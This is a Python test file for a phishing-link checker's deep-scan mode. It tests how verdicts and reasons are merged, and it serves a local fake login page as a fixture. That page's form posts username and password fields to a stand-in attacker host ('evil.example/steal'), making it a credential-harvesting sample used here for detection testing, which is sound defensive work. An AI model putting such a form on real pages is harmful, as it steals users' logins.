#!/usr/bin/env python3
"""check_link --deep 合并逻辑测试：本地假钓鱼页、verdict 合并、reasons 顺序、错误降级。"""
import http.server
import socketserver
import sys
import threading
from pathlib import Path

TESTS_DIR = Path(__file__).resolve().parent
SKILL_DIR = TESTS_DIR.parent
sys.path.insert(0, str(SKILL_DIR / "scripts"))

import check_link as cl  # noqa: E402
import deep_scan as ds  # noqa: E402

PHISH_HTML = """<!doctype html><html><head><title>Fake Login</title></head><body>
<form action="http://evil.example/steal" method="post">
  <input type="text" name="user">
  <input type="password" name="pwd">
</form></body></html>"""


class Handler(http.server.BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        pass

    def _headers(self):
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(PHISH_HTML.encode("utf-8"))))
        self.end_headers()

    def do_HEAD(self):
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()

    def do_GET(self):
        body = PHISH_HTML.encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


class Srv(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True
    allow_reuse_address = True


def test_merge_rules():
    def fake(verdict, reasons):
        return {"url": "https://x.test/", "final_url": "https://x.test/", "verdict": verdict,
                "reasons": reasons, "checks": {"static": {"命中的可疑特征": []}}}

    # safe + suspicious -> suspicious
    r = cl._merge_deep_result(
        fake("safe", ["判定为安全（safe）。"]),
        {"status": "ok"}, ["深度扫描命中高(3) 分。"], "suspicious")
    assert r["verdict"] == "suspicious", r["verdict"]
    assert r["reasons"][0] == "深度扫描命中高(3) 分。", r["reasons"]
    assert "判定为安全（safe）。" in r["reasons"], r["reasons"]
    assert r.get("deep") is True

    # unknown + unknown -> unknown
    r = cl._merge_deep_result(fake("unknown", ["结论句。"]), {"status": "ok"}, [], "unknown")
    assert r["verdict"] == "unknown"

    # deep error/skipped -> 保留快档 verdict
    for st in ("error", "skipped"):
        r = cl._merge_deep_result(fake("safe", ["判定为安全（safe）。"]), {"status": st}, [], None)
        assert r["verdict"] == "safe", (st, r["verdict"])
        assert r["checks"]["deep"]["status"] == st

    # reasons 总长 <=5，快档结论句保留
    long_fast = fake("unknown", ["结论句：信息不足，未发现明显静态特征。"] + ["说明%d" % i for i in range(4)])
    r = cl._merge_deep_result(long_fast, {"status": "ok"}, ["深度命中1", "深度命中2"], "suspicious")
    assert len(r["reasons"]) <= 5, r["reasons"]
    assert r["reasons"][0] == "深度命中1" and r["reasons"][1] == "深度命中2", r["reasons"]
    assert any("未发现明显静态特征" in x for x in r["reasons"]), r["reasons"]
    print("PASS 合并规则（verdict 严重度/reasons 顺序与长度/错误降级）")


def test_local_phish_deep():
    srv = Srv(("127.0.0.1", 0), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    url = "http://127.0.0.1:%d/phish" % srv.server_address[1]
    orig = cl._target_is_internal
    cl._target_is_internal = lambda host: False
    try:
        fast = cl.analyze(url)
        deep_obj, hits, dverdict = cl._run_deep_for_entry(url, timeout=20, fast_final_url=fast.get("final_url"))
        assert deep_obj.get("status") == "ok", deep_obj
        assert deep_obj.get("password_fields") == 1, deep_obj
        assert deep_obj["forms"] and deep_obj["forms"][0]["same_registrable_domain"] is False, deep_obj["forms"]
        assert hits, "应有深度命中理由"
        merged = cl._merge_deep_result(fast, deep_obj, hits, dverdict)
        assert merged["verdict"] in ("suspicious", "dangerous"), (fast["verdict"], dverdict, merged["verdict"])
        assert merged["deep"] is True
        assert merged["reasons"][0] == hits[0], merged["reasons"]
        idx = cl._find_fast_conclusion_index(fast["reasons"])
        assert idx is not None and fast["reasons"][idx] in merged["reasons"], merged["reasons"]
        assert len(merged["reasons"]) <= 5
        print("PASS 本地假钓鱼页 --deep: fast=%s deep=%s merged=%s" % (
            fast["verdict"], dverdict, merged["verdict"]))
        print("  reasons:", merged["reasons"])
    finally:
        cl._target_is_internal = orig
        srv.shutdown()


if __name__ == "__main__":
    test_merge_rules()
    test_local_phish_deep()
    print("ALL DEEP ENTRY TESTS PASSED")
